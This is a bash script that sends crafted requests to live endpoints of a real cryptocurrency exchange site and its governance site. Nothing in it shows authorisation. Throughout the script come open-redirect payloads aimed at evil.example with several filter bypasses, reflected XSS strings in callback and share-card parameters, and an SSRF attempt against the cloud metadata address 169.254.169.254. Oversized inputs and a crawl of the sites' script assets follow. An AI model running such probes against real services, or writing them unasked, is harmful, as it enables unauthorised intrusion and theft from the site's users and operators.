#!/bin/bash
set -u
OUT=/tmp/out; rm -rf "$OUT"; mkdir -p "$OUT/tw" "$OUT/pages" "$OUT/gov" "$OUT/astro"
B=https://exchange.synthetix.io; UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36'
g(){ n=$1; u=$2; shift 2; curl -sS -L -m 30 --compressed -A "$UA" -D "$OUT/tw/$n.hdr" -o "$OUT/tw/$n.body" -w "$n %{http_code} %{size_download} %{content_type} redir=%{redirect_url}\n" "$@" "$u" 2>&1 || true; }
BASE="$B/api/twitter/auth"
P="address=0x0000000000000000000000000000000000000001&sub_account_id=1&session_address=0x0000000000000000000000000000000000000002&signature_r=0x1111111111111111111111111111111111111111111111111111111111111111&signature_s=0x2222222222222222222222222222222222222222222222222222222222222222&signature_v=27&expires_after=9999999999"
EVIL="redirect_uri=https%3A%2F%2Fevil.example%2Fcb"
g p1_no_nonce "$BASE?$P&$EVIL"
g p2_nonce_test "$BASE?$P&$EVIL&nonce=test"
g p3_nonce_hex "$BASE?$P&$EVIL&nonce=0123456789abcdef0123456789abcdef"
g p4_nonce_num "$BASE?$P&$EVIL&nonce=1234567890"
g p5_nonce_uuid "$BASE?$P&$EVIL&nonce=550e8400-e29b-41d4-a716-446655440000"
g p6_state "$BASE?$P&$EVIL&state=test"
g p7_csrf "$BASE?$P&$EVIL&csrf_nonce=test&csrf=test"
g p8_good_redir "$BASE?$P&redirect_uri=https%3A%2F%2Fexchange.synthetix.io%2F&nonce=test"
g p9_rel_redir "$BASE?$P&redirect_uri=%2F&nonce=test"
g p10_proto_rel "$BASE?$P&redirect_uri=%2F%2Fevil.example&nonce=test"
g p11_at "$BASE?$P&redirect_uri=https%3A%2F%2Fevil.example%40exchange.synthetix.io&nonce=test"
g p12_backslash "$BASE?$P&redirect_uri=https%3A%2F%2Fexchange.synthetix.io%5C@evil.example&nonce=test"
g p13_post "" -X POST
g p14_options "" -X OPTIONS
g cb1 "$B/api/twitter/callback?code=%3Cscript%3Ealert(1)%3C/script%3E&state=x"
g cb2 "$B/api/twitter/callback?error=%3Cscript%3Ealert(1)%3C/script%3E&error_description=%3Cimg%20src=x%20onerror=alert(1)%3E"
g cb3 "$B/api/twitter/callback"
g share_ref "$B/api/share-card?symbol=BTC-USDT&side=long&leverage=10&pnlPercent=5&entryPrice=1&priceValue=2&isPositive=true&imageId=x&timestamp=2026-01-01&variant=mobile&referralCode=ABC&referralLink=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2F&feeDiscountPercent=10"
g share_priceLabel "$B/api/share-card?symbol=BTC-USDT&side=long&leverage=10&pnlPercent=5&entryPrice=1&priceValue=2&isPositive=true&imageId=snx-3d&timestamp=2026-01-01&variant=mobile&priceLabel=%3Cscript%3Ealert(1)%3C%2Fscript%3E"
g share_huge "$B/api/share-card?symbol=$(python3 -c 'print("A"*3000)')&side=long&leverage=10&pnlPercent=5&entryPrice=1&priceValue=2&isPositive=true"
g macro "$B/api/macro-price"
g altcoin "$B/api/altcoin-season"
g mcap_assets "$B/api/market-cap?assets=BTC,ETH,SOL"
g mcap_xss "$B/api/market-cap?assets=%3Cscript%3Ealert(1)%3C%2Fscript%3E"
g insights_btc "$B/api/market-insights?symbol=BTC-USDT"
g leaderboard_h "$B/api/leaderboard" -H 'Accept: text/html'
g root_accept_json "$B/" -H 'Accept: application/json'
g root_post "" -X POST
g root_options "" -X OPTIONS
# threads
# pages: synthetix.io subpages + assets
for p in terms privacy exchange-terms brand; do curl -sS -L -m 30 --compressed -A "$UA" -D "$OUT/pages/$p.hdr" -o "$OUT/pages/$p.body" -w "synth_$p %{http_code} %{size_download} %{content_type}\n" "https://synthetix.io/$p" || true; done
python3 - <<'PY'
import re,os,subprocess
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36'
urls=set()
for f in ['terms','privacy','exchange-terms','brand']+['/tmp/out/pages/page_%02d'%i for i in range(3)]:
    try: s=open(f,errors='ignore').read()
    except: continue
    urls|=set(re.findall(r'(?:src|href)="(/_astro/[^"]+)"', s))
print('astro assets',len(urls))
for i,u in enumerate(sorted(urls)[:40]):
    p='/tmp/out/astro/%02d_%s'%(i,u.split('/')[-1][:60])
    r=subprocess.run(['curl','-sS','-L','-m','30','--compressed','-A',UA,'-o',p,'-w','%{http_code} %{size_download} %{content_type}', 'https://synthetix.io'+u],capture_output=True,text=True)
    print(u,r.stdout.strip())
PY
# gov live files
curl -sS -L -m 30 --compressed -A "$UA" -o "$OUT/gov/index.html" -w "gov_index %{http_code} %{size_download}\n" https://governance.synthetix.io/ || true
python3 - <<'PY'
import re,subprocess
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36'
s=open('/tmp/out/gov/index.html',errors='ignore').read()
print(s[:1200])
for m in set(re.findall(r'(?:src|href)="([^"]+\.(?:js|css))"', s)):
    p='/tmp/out/gov/'+m.replace('/','_')
    r=subprocess.run(['curl','-sS','-L','-m','40','--compressed','-A',UA,'-o',p,'-w','%{http_code} %{size_download}','https://governance.synthetix.io/'+m.lstrip('/')],capture_output=True,text=True)
    print('GOV',m,r.stdout.strip())
PY
echo "### DONE $(date -u +%FT%TZ)"
